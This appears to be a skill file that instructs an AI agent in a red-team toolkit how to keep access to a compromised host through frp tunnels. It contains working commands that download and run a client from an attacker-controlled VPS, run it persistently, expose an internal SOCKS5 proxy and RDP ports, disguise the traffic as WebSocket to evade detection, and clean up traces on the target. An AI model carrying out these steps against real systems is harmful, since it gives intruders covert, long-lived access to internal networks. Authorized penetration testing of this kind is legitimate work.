---
name: frp-tunnel
description: "frp NAT traversal: run frps on your own VPS and frpc on the target to get stable socks5 and port mappings"
whenToUse: You already have command execution/RCE and the target has internet egress; you need a long-lived stable tunnel or to map an internal port so the user can reach it directly
role: internal
enabled: true
---

# frp (NAT traversal, the most stable long-term tunnel)

> **Load the VPS configuration first**: every `$REDTEAM_VPS_HOST` / `$VPS_USER` in this skill comes from the local configuration,
> written into `$DSH_HOME/.env` on first run by `bash $DSH_HOME/redteam/setup.sh`. Source it once before each command:
> ```bash
> set -a; . "$DSH_HOME/.env" 2>/dev/null || . "$HOME/.dsh/.env"; set +a
> VPS_USER="${REDTEAM_VPS_USER:-ubuntu}"; VPS="$REDTEAM_VPS_HOST"
> ```
> If it was never configured, run `setup.sh` once (skill `redteam-setup`); it also verifies SSH connectivity and the payload service.

`frp` is the **most stable and most commonly used** traversal approach: run `frps` (server) on the VPS and `frpc` (client) on the target,
mapping out the internal socks5 or any port. Compared with suo5/chisel it is **designed for long-term stable operation** (auto-reconnect, multiplexing, TLS),
so it suits the internal channel you **keep running long-term** after getting in.

**Division of labour**: have a WebShell → `suo5-tunnel`; only command execution and need to get inside fast → `chisel-tunnel`;
need **long-term stability + ports handed to the user for direct use** → this skill.

## Local binaries

| File | Path | Purpose |
| --- | --- | --- |
| frps | `$DSH_HOME/redteam/toolkit/frp/frps` | Server on the VPS |
| frpc | `$DSH_HOME/redteam/toolkit/frp/frpc` | Client on the target |

Already synced to the VPS payload directory `http://$REDTEAM_VPS_HOST:9100/`. The VPS also has a sample `frps` configuration.

## 1. VPS side: start frps (do this first)

```bash
# 1) Upload and prepare (local → VPS)
scp -i $DSH_HOME/redteam/toolkit/vps/id_rsa \
    $DSH_HOME/redteam/toolkit/frp/frps $VPS_USER@$REDTEAM_VPS_HOST:/root/frps

# 2) Write the configuration (on the VPS)
cat > /root/frps.toml <<'EOF'
bindPort = 7000                 # frpc connection port
auth.method = "token"
auth.token = "<random strong token>"   # Required: anything exposed to the internet must have a token, otherwise scanners freeload

# Optional: vhostHTTPPort / vhostHTTPSPort for HTTP-type traversal
EOF

# 3) Run it in tmux (must survive an SSH disconnect)
tmux new -s frps
/root/frps -c /root/frps.toml
```

**VPS security group**: allow `7000` (the frpc connection port) plus the ports mapped out later (e.g. `1080`, `13389`).

## 2. Target side: run frpc

```bash
# 1) Pull the binary (through the existing command-execution point)
curl -s http://$REDTEAM_VPS_HOST:9100/frpc -o /tmp/frpc && chmod +x /tmp/frpc

# 2) Write the configuration
cat > /tmp/frpc.toml <<'EOF'
serverAddr = "$REDTEAM_VPS_HOST"
serverPort = 7000
auth.method = "token"
auth.token = "<same token as frps>"

# ① Internal SOCKS5 (the most useful: the whole internal network becomes reachable)
[[proxies]]
name = "socks5"
type = "tcp"
remotePort = 1080
[proxies.plugin]
type = "socks5"

# ② Specific port mapping (e.g. internal RDP → VPS 13389)
# [[proxies]]
# name = "rdp"
# type = "tcp"
# localIP = "10.0.0.5"
# localPort = 3389
# remotePort = 13389

# ③ Optional: HTTP type (pair with frps's vhostHTTPPort when only 80/443 egress is allowed)
# [[proxies]]
# name = "web"
# type = "tcp"
# localIP = "10.0.0.6"
# localPort = 8080
# remotePort = 18080
EOF

# 3) Run it resident in the background (nohup + automatic reconnect on disconnect)
nohup /tmp/frpc -c /tmp/frpc.toml > /tmp/frpc.log 2>&1 &
# Windows target: frpc.exe -c C:\Windows\Temp\frpc.toml (can register a service with sc create for persistence)
```

## 3. Using the tunnel from your machine

```bash
# SOCKS5 mode: VPS:1080 is the internal entry point
proxychains4 -f runs/proxychains-1080.conf curl -s http://10.0.0.5/
# The config contains: socks5 $REDTEAM_VPS_HOST 1080
# ⛔ Do not edit /etc/proxychains4.conf, point -f at the temporary config under runs/

# Port-mapping mode: connect straight to the VPS port
rdesktop $REDTEAM_VPS_HOST:13389
mysql -h $REDTEAM_VPS_HOST -P 13306 -u root -p
```

## 4. Variants when egress is restricted

| Restriction | Handling |
| --- | --- |
| Only 80/443 egress | frps `bindPort = 443` (or run the HTTP type on 80 first), change the frpc port to match |
| A TLS middlebox intercepts | frp ships `transport.tls.enable = true` (on by default); if needed use `transport.protocol = "kcp"` or `websocket` |
| The target has no egress | The frp approach does not apply → use the WebShell-side tunnel (`suo5-tunnel`) |
| You need to look like normal traffic | `transport.protocol = "websocket"` + `transport.tls.enable = true` (looks like ordinary WebSocket over 443) |

## 5. Persistence and discipline

1. **Must run under tmux (server) / nohup (client)**, otherwise the tunnel dies the moment the session drops.
2. **The server must have `auth.token`**: port 7000 on a public VPS is scanned across the whole internet; no token means handing the internal network to strangers.
3. **Do not reuse tokens**: generate a fresh random token for every engagement; `pkill frps` / `pkill frpc` to shut down promptly when done.
4. **Mind the traces landed on the target**: put the binary and config in `/tmp` and clean them up afterwards; on Windows use the `Temp` directory.
5. Start work directly on the target the user gave you; if the user adds scope (a given C class, a given domain), follow the addition.

## 6. Output and recording (mandatory)

1. **Register the tunnel with `redteam_tunnel_add`**, filling in every field:
   - `kind`: `frp`;
   - `listen`: the address the user actually uses (e.g. `$REDTEAM_VPS_HOST:1080`);
   - `entry`: the target-side entry (e.g. `/tmp/frpc on 10.0.0.6 → VPS:7000`);
   - `reach`: **the measured reachable subnet**;
   - `entry_kind`: **`target-outbound`** (the target dials out to our frps — this is frp's typical shape);
     ⛔ opening a proxy only on your own VPS and filling in `self-only` → it will be marked "not a breach";
   - `command`: the full frps and frpc commands + configuration highlights (token redacted).
2. **Measure connectivity**: `curl --socks5-hostname $REDTEAM_VPS_HOST:1080 http://<TARGET>/`; register it as active only once it works;
   then re-check with `redteam_session_check`.
3. **Scoring**: `boundary` (the tunnel reaches the internal network, evidence "tunnel address | reachable subnet | internal target actually reached");
   lateral movement through it → `server-host`.
4. **Deliver to the user**: hand over a paste-ready `socks5://$REDTEAM_VPS_HOST:1080` or the mapped port, stating address and port.
5. `redteam_chain_add` for every key action (`stage_code=boundary-logical`), with `tool` holding the verbatim command and `result` a summary of the output
   (e.g. `frpc registered successfully, proxy socks5 start success`).
